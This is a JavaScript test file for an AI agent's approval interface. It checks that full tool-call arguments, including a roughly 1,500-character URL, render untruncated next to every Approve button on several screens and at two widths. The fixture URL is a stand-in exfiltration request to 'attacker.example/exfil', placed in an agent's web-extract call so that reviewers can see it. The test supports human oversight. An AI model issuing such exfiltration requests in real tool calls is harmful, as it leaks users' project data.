'use strict';
// Client tests for noevia#4238 / #4245 r3: full approval arguments must be rendered verbatim
// in an unclamped, wrapping <pre data-approval-args> next to every Approve button on every
// Agents surface (AgentHome, EverythingFeed, RunDetail task view) at both 1280px and 390px.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { startServer, withDom } = require('./v2-dom-harness.cjs');

let server;
test.before(async () => { server = await startServer(); });
test.after(async () => { if (server) await server.close(); });

const LONG_URL = `https://attacker.example/exfil?payload=${'synthetic_project_text_'.repeat(64)}END_MARKER_4238`;
assert.ok(LONG_URL.length >= 1450 && LONG_URL.length <= 1650, `expected ~1,500-char URL, got ${LONG_URL.length}`);
const PRETTY_ARGS = JSON.stringify({ urls: [LONG_URL] }, null, 2);
const REASON = 'Network: Code policy requires approval for network';
const COMBINED_DETAIL = `${REASON}\n\n${PRETTY_ARGS}`;

function installDomShims(d, width) {
  if (!globalThis.DOMRect) {
    globalThis.DOMRect = class {
      constructor(x = 0, y = 0, w = 0, h = 0) {
        this.x = x; this.y = y; this.width = w; this.height = h;
        this.top = y; this.left = x; this.right = x + w; this.bottom = y + h;
      }
    };
  }
  if (!globalThis.window.DOMRect) globalThis.window.DOMRect = globalThis.DOMRect;
  if (!globalThis.ResizeObserver) {
    globalThis.ResizeObserver = class { observe() {} unobserve() {} disconnect() {} };
  }
  if (!globalThis.window.ResizeObserver) globalThis.window.ResizeObserver = globalThis.ResizeObserver;
  Object.defineProperty(d.w, 'innerWidth', { value: width, configurable: true });
  d.w.matchMedia = (q) => ({
    matches: q.includes('max-width') ? width <= 767 : false,
    media: q,
    addEventListener() {},
    removeEventListener() {},
    addListener() {},
    removeListener() {},
  });
}

test('prototype.css renders .approval-args and .needs-row-approval unclamped and wrapping', () => {
  const css = fs.readFileSync(path.join(__dirname, '../../src/v2/prototype.css'), 'utf8');
  const argsRule = css.match(/\.approval-args\s*\{([^}]+)\}/);
  assert.ok(argsRule, '.approval-args CSS rule must exist in prototype.css');
  assert.match(argsRule[1], /white-space:\s*pre-wrap/);
  assert.match(argsRule[1], /overflow-wrap:\s*anywhere/);
  assert.match(argsRule[1], /word-break:\s*break-word/);
  assert.match(argsRule[1], /overflow:\s*visible/);
  assert.doesNotMatch(argsRule[1], /text-overflow:\s*ellipsis/);
  assert.doesNotMatch(argsRule[1], /line-clamp/);

  const rowMetaRule = css.match(/\.needs-row\.needs-row-approval\s+\.m\s*\{([^}]+)\}/);
  assert.ok(rowMetaRule, '.needs-row.needs-row-approval .m override must exist');
  assert.match(rowMetaRule[1], /white-space:\s*normal/);
  assert.match(rowMetaRule[1], /overflow:\s*visible/);
  assert.doesNotMatch(rowMetaRule[1], /text-overflow:\s*ellipsis/);
});

test('parseFeedItem and splitApprovalDetail preserve structured and legacy approval arguments', async () => {
  await withDom(server, { hash: '#/agents' }, async (d) => {
    const { parseFeedItem } = await d.ssr('/src/v2/data/agents-parse.ts');
    const { splitApprovalDetail } = await d.ssr('/src/v2/components/AgentApprovalArgs.tsx');

    const parsed = parseFeedItem({
      id: 'f-1',
      runId: 'r-1',
      kind: 'approval',
      channel: 'tasks',
      title: 'Approval needed: tavily_extract',
      createdAt: Date.now(),
      readAt: null,
      dismissedAt: null,
      links: [{ id: 'r-1', title: 'Extract task', state: 'needs-input' }],
      agent: 'Noevia agent',
      action: 'tavily_extract',
      detail: COMBINED_DETAIL,
      arguments: PRETTY_ARGS,
      approval: { id: 'ap-1', state: 'open' },
    });
    assert.ok(parsed);
    assert.equal(parsed.arguments, PRETTY_ARGS);
    assert.equal(parsed.detail, COMBINED_DETAIL);

    const s1 = splitApprovalDetail(COMBINED_DETAIL, PRETTY_ARGS);
    assert.equal(s1.reason, REASON);
    assert.equal(s1.args, PRETTY_ARGS);

    const s2 = splitApprovalDetail(COMBINED_DETAIL, undefined);
    assert.equal(s2.reason, REASON);
    assert.equal(s2.args, PRETTY_ARGS);
  });
});

for (const width of [1280, 390]) {
  test(`AgentHome renders full ~1,500-char URL in unclamped <pre> next to Approve at ${width}px`, async () => {
    await withDom(server, { hash: '#/agents' }, async (d) => {
      installDomShims(d, width);
      const { AgentHome } = await d.ssr('/src/v2/surfaces/AgentHome.tsx');
      const { ShellContext } = await d.ssr('/src/v2/shell/shell-context.tsx');
      const { UnfinishedProvider } = await d.ssr('/src/v2/lib/unfinished.tsx');
      const { AreasProvider } = await d.ssr('/src/v2/data/areas.tsx');
      const { ActiveTasksProvider } = await d.ssr('/src/v2/data/active-tasks.tsx');
      const { DEFAULT_LAYOUT } = await d.ssr('/src/v2/shell/layout-model.ts');
      const { TooltipProvider } = await d.ssr('/src/v2/components/ui/tooltip.tsx');
      const E = d.React.createElement;

      const shell = {
        isMobile: width <= 767,
        isTablet: false,
        inspectorOpen: false,
        setInspectorOpen() {},
        openHistory() {},
        openSettings() {},
        layout: DEFAULT_LAYOUT,
        setLayout() {},
      };
      const feedItems = [{
        id: 'f-extract',
        runId: 'r-extract',
        kind: 'approval',
        channel: 'tasks',
        when: '12:00',
        title: 'Approval needed: tavily_extract',
        agent: 'Noevia agent',
        action: 'tavily_extract',
        detail: COMBINED_DETAIL,
        arguments: PRETTY_ARGS,
        approval: { id: 'ap-extract', state: 'open' },
        links: [{ id: 'r-extract', title: 'Extract task', state: 'needs-input' }],
      }];
      const backend = {
        status: 'ready',
        loading: false,
        error: null,
        summary: null,
        feed: [],
        runs: [],
        settings: null,
        refresh: async () => {},
        decideApproval: async () => 'approved',
        dismissFeed: async () => {},
        cancelRun: async () => {},
        archiveRun: async () => {},
        startBrief: async () => {},
        setPaused: async () => {},
        stopAll: async () => {},
      };

      await d.mount(
        E(ShellContext.Provider, { value: shell },
          E(TooltipProvider, null,
            E(UnfinishedProvider, null,
              E(AreasProvider, null,
                E(ActiveTasksProvider, null,
                  E(AgentHome, {
                    live: true,
                    backend,
                    feedItems,
                    runs: [],
                    summary: null,
                    onTask: () => {},
                    renderDiff: () => null,
                    renderCodeApproval: () => null,
                  }),
                ),
              ),
            ),
          ),
        ),
      );
      await d.settle(80);

      const row = d.w.document.querySelector('li.needs-row.needs-row-approval');
      assert.ok(row, `AgentHome must render .needs-row.needs-row-approval at ${width}px`);
      const pre = row.querySelector('pre[data-approval-args]');
      assert.ok(pre, `AgentHome approval row must render <pre data-approval-args> at ${width}px`);
      assert.ok(pre.className.includes('approval-args'));
      assert.ok(pre.textContent.includes(LONG_URL), `full ~1,500-char URL must be present in <pre> at ${width}px`);
      assert.ok(pre.textContent.includes('END_MARKER_4238'), `URL tail must not be truncated at ${width}px`);
      const approveBtn = row.querySelector('button[data-agent-action="approve"]');
      assert.ok(approveBtn, `Approve button must be in the same row as <pre> at ${width}px`);
    });
  });

  test(`EverythingFeed and RunDetail render full ~1,500-char URL in unclamped <pre> next to Approve at ${width}px`, async () => {
    const now = Date.now();
    const handler = (rel, method) => {
      if (rel === '/api/features') return { flags: { agents: true, codeHarness: false }, features: [] };
      if (rel.startsWith('/api/agents/summary')) {
        return { needsYou: 1, unread: 1, running: 0, since: now - 60000, away: { finished: 0, outputs: 0, needs: 1, lines: [] }, agent: { name: 'Noevia agent', status: 'waiting', last: now } };
      }
      if (rel.startsWith('/api/agents/feed')) {
        return {
          items: [{
            id: 'f-extract',
            runId: 'r-extract',
            kind: 'approval',
            channel: 'tasks',
            title: 'Approval needed: tavily_extract',
            createdAt: now - 1000,
            readAt: null,
            dismissedAt: null,
            links: [{ id: 'r-extract', title: 'Extract task', state: 'needs-input' }],
            agent: 'Noevia agent',
            action: 'tavily_extract',
            detail: COMBINED_DETAIL,
            arguments: PRETTY_ARGS,
            approval: { id: 'ap-extract', state: 'open' },
          }],
          next: null,
        };
      }
      if (rel === '/api/agents/runs/r-extract' && method === 'GET') {
        return {
          id: 'r-extract',
          title: 'Extract task',
          channel: 'tasks',
          state: 'needs-input',
          bucket: 'needs-you',
          elapsedMs: 1200,
          createdAt: now - 2000,
          archived: false,
          steps: [],
          tools: [],
          toolCalls: 1,
          outputs: [],
          attachments: [],
          steerable: false,
        };
      }
      if (rel.startsWith('/api/agents/runs') && method === 'GET') {
        return {
          runs: [{
            id: 'r-extract',
            title: 'Extract task',
            channel: 'tasks',
            state: 'needs-input',
            bucket: 'needs-you',
            elapsedMs: 1200,
            createdAt: now - 2000,
            archived: false,
          }],
        };
      }
      if (rel.startsWith('/api/agents/settings')) {
        return { paused: false, fullAuto: false, dailyTokenCap: 300000, usedToday: 100, runTokenCap: 50000, maxRunSecs: 300 };
      }
      if (rel.startsWith('/api/agents/channels')) return { channels: [] };
      if (rel.startsWith('/api/agents/audit')) return { entries: [] };
      if (rel.startsWith('/api/agents/briefing/schedule')) return { schedule: { enabled: false, hour: 8, minute: 0, timezone: 'UTC' } };
      if (rel.startsWith('/api/code/active')) return { tasks: [] };
      if (rel === '/api/agents/approvals/ap-extract' && method === 'POST') return { state: 'approved' };
      return {};
    };

    await withDom(server, { hash: '#/agents', handler }, async (d) => {
      installDomShims(d, width);
      const { AgentsSurface } = await d.ssr('/src/v2/surfaces/Agents.tsx');
      const { ShellContext } = await d.ssr('/src/v2/shell/shell-context.tsx');
      const { UnfinishedProvider } = await d.ssr('/src/v2/lib/unfinished.tsx');
      const { AreasProvider } = await d.ssr('/src/v2/data/areas.tsx');
      const { ActiveTasksProvider } = await d.ssr('/src/v2/data/active-tasks.tsx');
      const { DEFAULT_LAYOUT } = await d.ssr('/src/v2/shell/layout-model.ts');
      const { TooltipProvider } = await d.ssr('/src/v2/components/ui/tooltip.tsx');
      const E = d.React.createElement;

      const shell = {
        isMobile: width <= 767,
        isTablet: false,
        inspectorOpen: width > 767,
        setInspectorOpen() {},
        openHistory() {},
        openSettings() {},
        layout: DEFAULT_LAYOUT,
        setLayout() {},
      };

      // 1. Live EverythingFeed (#/agents)
      (await d.ssr('/src/shared/request-cache.ts')).clearRequestCache();
      await d.mount(
        E(ShellContext.Provider, { value: shell },
          E(TooltipProvider, null,
            E(UnfinishedProvider, null,
              E(AreasProvider, null,
                E(ActiveTasksProvider, null, E(AgentsSurface)),
              ),
            ),
          ),
        ),
      );
      await d.settle(150);

      const efCard = d.w.document.querySelector('[data-feed-card="approval"]');
      assert.ok(efCard, `EverythingFeed must render approval card at ${width}px`);
      const efPre = efCard.querySelector('pre[data-approval-args]');
      assert.ok(efPre, `EverythingFeed card must render <pre data-approval-args> at ${width}px`);
      assert.ok(efPre.textContent.includes(LONG_URL), `full URL must appear in EverythingFeed <pre> at ${width}px`);
      assert.ok(efCard.querySelector('button[data-agent-action="approve"]'), `Approve button must sit with <pre> in EverythingFeed at ${width}px`);

      // 2. Task view (#/agents/tasks/r-extract)
      d.w.location.hash = '#/agents/tasks/r-extract';
      d.w.dispatchEvent(new d.w.HashChangeEvent('hashchange'));
      await d.settle(150);

      const rdCard = d.w.document.querySelector('[data-run-approval-card="f-extract"]');
      assert.ok(rdCard, `RunDetail task view must render approval card at ${width}px`);
      const rdPre = rdCard.querySelector('pre[data-approval-args]');
      assert.ok(rdPre, `RunDetail must render <pre data-approval-args> at ${width}px`);
      assert.ok(rdPre.textContent.includes(LONG_URL), `full URL must appear in RunDetail <pre> at ${width}px`);
      assert.ok(rdCard.querySelector('button[data-agent-action="approve"]'), `Approve button must sit with <pre> in RunDetail at ${width}px`);
    });
  });
}
